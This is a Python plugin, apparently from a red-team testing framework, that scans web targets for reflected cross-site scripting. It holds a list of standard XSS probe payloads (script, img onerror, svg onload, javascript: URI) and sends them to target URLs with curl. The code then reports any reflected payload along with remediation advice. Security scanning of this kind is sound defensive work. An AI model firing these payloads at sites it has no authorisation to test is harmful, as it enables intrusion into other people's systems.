"""
redteam/plugins/xss_scanner.py
Reflected XSS Scanner Plugin.

Injects common XSS payloads into URL parameters via curl,
then checks if the payload is reflected in the HTTP response body.

Uses ToolAdapterBridge for consistent execution.
MITRE ATT&CK: T1059.007 (Command and Scripting Interpreter: JavaScript)
"""

from __future__ import annotations

import html
import logging
import os
import re
import time
import urllib.parse
from datetime import datetime, timezone
from typing import Dict, List, Optional

from redteam.models import (
    AttackResult,
    ExecutionOutcome,
    PluginCapability,
    PluginExecutionContext,
    RedTeamFinding,
)
from redteam.plugin_base import RedTeamPlugin

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# XSS Payloads — ordered by detection reliability
# ---------------------------------------------------------------------------

XSS_PAYLOADS: List[Dict[str, str]] = [
    {
        "id": "script_alert",
        "payload": '<script>alert("XSS")</script>',
        "marker": '<script>alert("XSS")</script>',
        "severity": "High",
    },
    {
        "id": "img_onerror",
        "payload": '<img src=x onerror=alert(1)>',
        "marker": 'onerror=alert(1)',
        "severity": "High",
    },
    {
        "id": "svg_onload",
        "payload": '<svg onload=alert(1)>',
        "marker": '<svg onload=alert(1)>',
        "severity": "High",
    },
    {
        "id": "event_handler",
        "payload": '" onmouseover="alert(1)" x="',
        "marker": 'onmouseover="alert(1)"',
        "severity": "Medium",
    },
    {
        "id": "javascript_uri",
        "payload": "javascript:alert(1)",
        "marker": "javascript:alert(1)",
        "severity": "Medium",
    },
    {
        "id": "template_literal",
        "payload": "${alert(1)}",
        "marker": "${alert(1)}",
        "severity": "Low",
    },
]


class XSSScannerPlugin(RedTeamPlugin):
    """Reflected XSS detection via payload injection and reflection check."""

    def name(self) -> str:
        return "xss_scanner"

    def category(self) -> str:
        return "web"

    def mitre_ids(self) -> List[str]:
        return ["T1059.007"]

    def capabilities(self) -> PluginCapability:
        return PluginCapability(
            requires_network=True,
            requires_docker=False,
            safe_mode_supported=True,
            destructive=False,
            evidence_level="stdout",
            supports_scope_filtering=True,
            supports_timeout_override=True,
            default_timeout=60,
        )

    def run(self, context: PluginExecutionContext) -> AttackResult:
        """Inject XSS payloads into URL parameters and check for reflection."""
        t0 = time.time()
        target_url = context.base_url or f"http://{context.target_host}"
        findings: List[RedTeamFinding] = []
        all_raw_output: List[str] = []
        evidence_files: List[str] = []

        # Get parameters to test from config, or use defaults
        params = context.config.get("_test_params", ["q", "search", "id", "query", "input"])

        for param in params:
            for payload_info in XSS_PAYLOADS:
                # Check cancellation
                if context.cancel_event and context.cancel_event.is_set():
                    break

                encoded_payload = urllib.parse.quote(payload_info["payload"], safe="")
                test_url = f"{target_url}?{param}={encoded_payload}"

                # Execute via tool_runner or mock
                if context.tool_runner:
                    command = f'curl -s --max-time {context.timeout} "{test_url}"'
                    result = context.tool_runner.run_tool("curl", command, timeout=context.timeout)
                    response_body = result.raw_output
                else:
                    # Test mode: use mock responses
                    mock_responses = context.config.get("_mock_responses", {})
                    key = f"{param}_{payload_info['id']}"
                    response_body = mock_responses.get(key, "")

                all_raw_output.append(f"--- {param}={payload_info['id']} ---\n{response_body[:500]}")

                # Check if payload marker is reflected in response
                if response_body and payload_info["marker"].lower() in response_body.lower():
                    findings.append(RedTeamFinding(
                        title=f"Reflected XSS via '{param}' parameter ({payload_info['id']})",
                        severity=payload_info["severity"],
                        finding_type="XSS",
                        url=test_url,
                        parameter=param,
                        evidence_snippet=(
                            f"Payload '{payload_info['payload']}' was reflected "
                            f"in the response body without sanitization."
                        ),
                        mitre_ids=["T1059.007"],
                        remediation=(
                            "Encode all user input before rendering in HTML. "
                            "Use Content-Security-Policy to block inline scripts. "
                            "Apply input validation and output encoding."
                        ),
                        confidence="LIKELY",
                    ))

        # Write evidence
        if context.evidence_dir and all_raw_output:
            evidence_path = os.path.join(
                context.evidence_dir, f"xss_scan_{context.target_host}.txt"
            )
            try:
                os.makedirs(context.evidence_dir, exist_ok=True)
                with open(evidence_path, "w", encoding="utf-8") as f:
                    f.write(f"# XSS Scan: {target_url}\n")
                    f.write(f"# Timestamp: {datetime.now(timezone.utc).isoformat()}\n")
                    f.write(f"# Parameters tested: {', '.join(params)}\n")
                    f.write(f"# Payloads tested: {len(XSS_PAYLOADS)}\n\n")
                    f.write("\n\n".join(all_raw_output))
                evidence_files.append(evidence_path)
                for finding in findings:
                    finding.evidence_path = evidence_path
            except OSError as e:
                logger.warning(f"[XSSScanner] Could not write evidence: {e}")

        duration = round(time.time() - t0, 3)
        outcome = ExecutionOutcome.SUCCESS if findings else ExecutionOutcome.NO_SIGNAL

        return AttackResult(
            outcome=outcome,
            plugin_name=self.name(),
            target=target_url,
            findings=findings,
            raw_output="\n".join(all_raw_output[:5]),  # Truncate for AttackResult
            evidence_files=evidence_files,
            duration_sec=duration,
            started_at=datetime.fromtimestamp(t0, tz=timezone.utc).isoformat(),
            finished_at=datetime.now(timezone.utc).isoformat(),
        )
